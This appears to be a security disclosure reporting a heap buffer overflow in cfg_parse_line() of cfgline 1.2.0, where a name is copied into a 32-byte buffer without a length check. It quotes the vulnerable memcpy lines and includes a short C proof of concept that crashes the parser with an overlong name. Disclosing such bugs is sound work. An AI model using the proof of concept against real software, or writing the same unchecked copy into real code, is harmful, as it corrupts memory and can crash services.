# Heap buffer overflow in cfg_parse_line() with long names

I found that a config line with a very long name crashes the parser in cfgline 1.2.0. The name is
copied into a fixed 32 byte buffer without a length check.

## Details

The function `cfg_parse_line()` in `src/cfgline.c` copies the name into the heap buffer:

```c
  memcpy(entry->name, line, length);
  entry->name[length] = '\0';
```

`length` comes from the input, so a name longer than `CFG_NAME_MAX` overflows the buffer (CWE-122).

## Proof of concept

```c
#include "cfgline.h"
#include <string.h>

int main(void)
{
  char line[200];
  memset(line, 'A', sizeof(line));
  strcpy(line + 120, "=x");
  cfg_free(cfg_parse_line(line));
  return 0;
}
```

## Impact

An attacker who controls a config line can corrupt the heap and crash the program.

Environment: Debian 13, gcc 14.2
